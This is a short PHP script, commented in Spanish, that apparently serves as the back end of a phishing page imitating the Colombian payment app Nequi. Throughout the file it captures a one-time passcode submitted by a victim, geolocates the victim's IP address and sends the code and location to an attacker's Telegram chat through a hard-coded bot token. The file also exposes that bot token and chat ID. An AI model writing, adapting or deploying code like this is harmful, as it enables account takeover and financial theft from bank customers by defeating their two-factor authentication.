
<?php
// === CONFIGURA ESTO ===
$botToken = "7434874993:AAELz5gKlpCEnhSQbmSp7B24Jkoorn6_quU";
$chatId = "5474544277";

// Captura el OTP enviado desde el formulario
$otp = isset($_POST['otp']) ? $_POST['otp'] : 'No recibido';

// Captura IP, ciudad y país (opcional)
$ip = $_SERVER['REMOTE_ADDR'];
$geo = json_decode(file_get_contents("http://ip-api.com/json/$ip"), true);
$city = $geo['city'] ?? 'Desconocida';
$country = $geo['country'] ?? 'Desconocido';

// Mensaje que se enviará a Telegram
$message = "🔐 <b>NEQUI - OTP 2 Recibido</b>\n\n"
         . "📲 Código: <code>$otp</code>\n"
         . "🌎 IP: <b>$ip</b>\n"
         . "🏙️ Ciudad: <b>$city</b>\n"
         . "🇨🇴 País: <b>$country</b>";

// Enviar a Telegram
$url = "https://api.telegram.org/bot$botToken/sendMessage";
$params = [
    'chat_id' => $chatId,
    'text' => $message,
    'parse_mode' => 'HTML'
];

// Ejecutar la solicitud
file_get_contents($url . '?' . http_build_query($params));

// Opcionalmente, puedes devolver una respuesta al navegador
http_response_code(200);
echo "OTP enviado correctamente";
?>
